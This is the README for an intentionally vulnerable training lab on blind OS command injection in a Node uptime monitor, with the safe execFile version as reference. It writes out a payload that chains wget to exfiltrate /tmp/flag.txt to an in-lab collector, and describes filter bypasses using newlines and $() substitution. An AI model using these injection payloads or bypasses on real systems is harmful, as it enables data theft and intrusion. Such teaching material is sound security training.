# ZAP-LABS · Lab 17 — Blind OS Command Injection ("Pulsecheck")

A background uptime monitor. `POST /api/monitor {host}` runs `nslookup <host>` by **shelling out**
(`child_process.exec`) but returns **only that it ran and how long it took — never the command
output**. That's the "blind" twist: you can inject, but you can't read the result in the response, so
you exfiltrate **out-of-band**.

Two side channels the lab gives you:
- **Response timing** — the check runs synchronously, so an injected `sleep` delays the reply.
- **In-lab OOB collector** — `GET /collect?d=…` records a beacon; the SPA's **Beacon monitor** polls
  `/api/collected`. Send the flag here with an injected `wget`.

Sign in with **`demo` / `demo123`**. `/robots.txt` notes the blind shell-out, the collector, and the
flag file (`/tmp/flag.txt`).

## Tiers (`SEC_LEVEL`)
All exfiltrate the flag via a `wget` beacon to the in-lab collector; the tiers change how you chain it:
- **low** — no filter → `; wget -qO- http://127.0.0.1:3000/collect?d=$(cat /tmp/flag.txt)`
- **medium** — strips `;` and `&` → chain with a **newline** instead.
- **high** — strips `;`, `&`, `|` and newlines → run wget via **command substitution** `$( … )` — its
  output is discarded but the HTTP beacon (side effect) still fires.
- **impossible** — no shell: `execFile('nslookup', [host])` → the host is one argv element, nothing
  else runs (unscored reference).

## Run
```bash
npm install && npm --prefix web install
npm run dev        # tsx server on :3000
# Shell semantics are OS-specific (;/newline only chain under /bin/sh, not Windows cmd.exe) and the
# beacon targets the app's own :3000 — validate via the Docker smoke: labs/smoke-test.sh 17
```

The flag is injected per instance via `FLAG` and written to `/tmp/flag.txt`; files live under `/tmp`
(writable tmpfs; rootfs stays read-only). The container is `isolated`, so the beacon reaches the
in-lab collector but nothing on the internet.
